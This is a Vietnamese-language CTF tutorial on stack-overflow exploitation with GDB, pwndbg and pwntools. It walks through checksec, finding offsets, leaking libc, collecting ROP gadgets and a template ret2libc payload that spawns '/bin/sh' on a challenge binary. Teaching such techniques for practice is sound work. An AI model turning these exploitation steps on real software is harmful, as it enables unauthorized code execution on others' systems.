# 1. Chuẩn bị & thu thập thông tin

- Kiểm tra cơ chế bảo vệ  
    bash  
    checksec ./challenge  
    Xác định:

- NX – có thể thực thi code trên stack?
- Canary – có stack cookie?
- PIE – binary có bị random địa chỉ?
- RELRO – Partial/Full – ảnh hưởng đến GOT overwrite.

- Phân tích tĩnh  
    Dùng Ghidra / IDA hoặc objdump -d, strings để hiểu luồng chương trình, xác định các hàm nhạy cảm: gets, printf, strcpy, malloc, free, system, win, v.v.

- Xác định phiên bản libc  
    Nếu bài có cung cấp libc, dùng ldd hoặc strings libc.so.6 | grep "GNU C Library".  
    Nếu không, có thể leak địa chỉ để xác định libc sau.

# 2. Chạy thử & xác định lỗ hổng

-Chạy chương trình trong GDB  
  
gdb ./challenge  
(hoặc gdb -q ./challenge)

-Tạo input đặc biệt để tìm lỗi  
Dùng pattern để xác định offset (nếu lỗi buffer overflow):  
gdb  
pattern create 200  
Copy chuỗi pattern, chạy chương trình, dán vào chỗ nhập, chờ crash.  
Khi crash, dùng:  
gdb  
pattern offset $rsp   # hoặc $rip, tùy vào thanh ghi bị ghi đè  
Kết quả cho biết offset từ buffer đến thanh ghi điều khiển (return address).

- Xác định vùng nhớ quan trọng  
    gdb  
    vmmap          # xem layout bộ nhớ (stack, heap, libc, binary)  
    telescope $rsp 20   # (pwndbg) hiển thị stack

# 3. Gỡ lỗi chi tiết & khai thác từng bước

Tùy vào lỗ hổng (stack overflow, heap, format string, UAF, v.v.) mà các bước sẽ khác nhau. Dưới đây là ví dụ với stack overflow (thường gặp):

### a. Xác định offset và khả năng điều khiển RIP

Sau khi có offset, đặt breakpoint ngay trước hàm nhập (ví dụ gets), chạy và kiểm tra xem có thể ghi đè return address không.

### b. Leak địa chỉ để vượt ASLR/PIE

Nếu cần leak libc hoặc PIE base:

- Tìm một hàm printf/puts có thể in dữ liệu từ stack hoặc GOT.
- Dùng overflow để gọi hàm in (ví dụ puts(puts@got)) rồi quay lại main để tiếp tục.

Trong GDB, có thể lấy địa chỉ GOT bằng:

gdb

info functions  
p &puts

hoặc xem trong vmmap và tính offset.

### c. Tìm ROP gadgets

Dùng ropper hoặc ROPgadget ngoài, hoặc trong pwndbg có rop (nếu có plugin).

Cần tìm các gadget như:

- pop rdi; ret để đặt tham số cho hàm (x64).
- pop rsi; pop r15; ret nếu cần tham số thứ hai.
- syscall; ret nếu dùng shellcode.

Trong GDB có thể tìm bằng:

gdb

rop --grep "pop rdi"

### d. Xây dựng payload

- Nếu có win function (hàm in flag) thì chỉ cần gọi nó.
- Nếu không, thường là gọi system("/bin/sh") hoặc dùng one gadget (tìm bằng one_gadget libc.so.6).
- Cần tính toán địa chỉ runtime dựa trên leak.

# 4. Viết exploit & chạy thử

Sử dụng Python (pwntools) để tự động hóa:
```python
python

from pwn import *

p = process('./challenge')  
# hoặc p = remote('host', port)

# leak step  
p.sendlineafter(b':', payload_leak)leak = u64(p.recv(8))libc_base = leak - libc.symbols['puts']  
…

# final payloadpayload = b'A'*offset + p64(pop_rdi) + p64(binsh) + p64(system)  
p.sendline(payload)  
p.interactive()

```

- Trong quá trình viết exploit, có thể mở một terminal GDB đính kèm để debug:  
    ```python
    p = process(['./challenge'], env={'LD_PRELOAD': './libc.so.6'})  
    gdb.attach(p, '''  
    b *main+123  
    continue  
    ''')
    ```
    
- Điều này giúp kiểm tra payload trong GDB trực tiếp.

# 5. Một số kỹ thuật mở rộng với GDB

|   |   |
|---|---|
|Mục đích|Lệnh trong pwndbg / gef|
|Xem stack|telescope $rsp 20|
|Xem heap|heap (pwndbg chi tiết hơn)|
|Xem canary|canary (gef)|
|Xem thông tin quy trình|vmmap, info proc mappings|
|Breakpoint có điều kiện|b *0x401234 if $rax == 0|
|Theo dõi giá trị thay đổi|watch *0x7fffffffe2a0|
|Ghi nhớ layout|save breakpoints / source|

# 6. Lưu ý thực tế

- Luôn kiểm tra lại offset vì có thể thay đổi giữa các lần chạy do ASLR (nhưng offset từ buffer đến return address là hằng số).
- Đối với heap exploitation, cần hiểu rõ cấu trúc chunk, dùng heap để xem các bins, fastbins, tcache.
- Đối với format string, dùng fmtstr của pwntools hoặc thủ công xác định offset bằng %p trong GDB.

Tóm tắt quy trình

1. Kiểm tra bảo vệ → 2. Phân tích tĩnh → 3. Xác định lỗ hổng bằng GDB (pattern, offset, leak) → 4. Xây dựng exploit (ROP, shellcode, one gadget) → 5. Chạy thử và chỉnh sửa → 6. Khai thác từ xa.

GDB giúp bạn “nhìn thấy” những gì chương trình đang làm, từ đó điều chỉnh payload chính xác đến từng byte. Kết hợp với pwntools, bạn có thể tự động hóa toàn bộ quá trình.